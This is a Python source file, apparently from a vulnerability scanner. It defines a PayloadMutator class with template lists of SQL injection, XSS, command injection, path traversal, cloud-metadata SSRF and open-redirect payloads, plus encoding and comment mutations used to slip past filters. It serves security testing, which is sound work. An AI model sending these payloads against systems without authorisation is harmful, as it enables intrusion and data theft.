"""
PayloadMutator — Intelligent attack payload generation and variation.

Generates context-aware mutations for multiple vulnerability classes:
  - SQL Injection (SQLi)
  - Cross-Site Scripting (XSS)
  - Command Injection
  - Path Traversal
  - SSRF / Open Redirect

Includes encoding variants, case randomization, and nested payload support.
"""

import random
import base64
import urllib.parse
from typing import List, Dict, Any

class PayloadMutator:
    """
    Generates mutated variants of base attack payloads.
    """

    def __init__(self):
        self._templates = {
            "sqli": [
                "' OR '1'='1",
                "' OR 1=1 --",
                "\" OR \"\"=\"",
                "' UNION SELECT NULL--",
                "' AND SLEEP(5)--",
                "admin'--",
                "1' ORDER BY 1--",
                "1' GROUP BY 1--",
            ],
            "xss": [
                "<script>alert(1)</script>",
                "\"><script>alert(1)</script>",
                "<img src=x onerror=alert(1)>",
                "javascript:alert(1)",
                "<svg onload=alert(1)>",
                "\" onmouseover=\"alert(1)",
                "'><details open ontoggle=alert(1)>",
            ],
            "cmd_injection": [
                "; ls -la",
                "&& ls -la",
                "| ls -la",
                "`ls -la`",
                "$(ls -la)",
                "; id",
                "| id",
            ],
            "path_traversal": [
                "../../../../etc/passwd",
                "..\\..\\..\\..\\windows\\win.ini",
                "/etc/passwd",
                "../../../../../../../../../../../../etc/passwd%00",
            ],
            "ssrf": [
                "http://127.0.0.1:80",
                "http://localhost:80",
                "http://169.254.169.254/latest/meta-data/",
            ],
            "open_redirect": [
                "https://google.com",
                "//google.com",
                "/%09/google.com",
                "/?url=https://google.com",
            ],
            "echo_test": [
                "CG_RT3_PROBE_777",
                "cyberguard_test_payload",
            ]
        }

    def get_payloads(self, vuln_type: str, count: int = 5) -> List[str]:
        """Get a list of payloads for a specific vulnerability type."""
        base_payloads = self._templates.get(vuln_type, [])
        if not base_payloads:
            return []
        
        results = []
        for _ in range(count):
            base = random.choice(base_payloads)
            results.append(self.mutate(base))
        
        return list(set(results))

    def mutate(self, payload: str) -> str:
        """Apply random mutations to a payload."""
        mutations = [
            self._to_uppercase,
            self._url_encode,
            self._double_url_encode,
            self._add_random_comments,
            lambda x: x  # Identity mutation
        ]
        
        mutation_fn = random.choice(mutations)
        return mutation_fn(payload)

    def _to_uppercase(self, payload: str) -> str:
        return payload.upper()

    def _url_encode(self, payload: str) -> str:
        return urllib.parse.quote(payload)

    def _double_url_encode(self, payload: str) -> str:
        return urllib.parse.quote(urllib.parse.quote(payload))

    def _add_random_comments(self, payload: str) -> str:
        if " " in payload:
            return payload.replace(" ", "/**/")
        return payload
